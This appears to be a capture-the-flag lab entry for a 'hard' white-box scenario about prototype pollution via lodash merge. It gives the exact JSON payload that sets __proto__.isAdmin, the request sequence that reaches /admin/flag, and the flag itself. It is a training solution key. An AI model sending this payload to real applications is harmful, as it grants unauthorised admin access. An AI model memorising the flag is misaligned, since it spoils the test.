# Scenario 173 — Prototype pollution via lodash merge

**Port:** 8173 · **Difficulty:** hard · **Mode:** white-box · **Vuln:** PROTO-POL

POST `{"__proto__":{"isAdmin":true}}` then GET /admin/flag.

## Flag
`FLAG{aa87e2a1ddf2c016b45212178544c1af}`
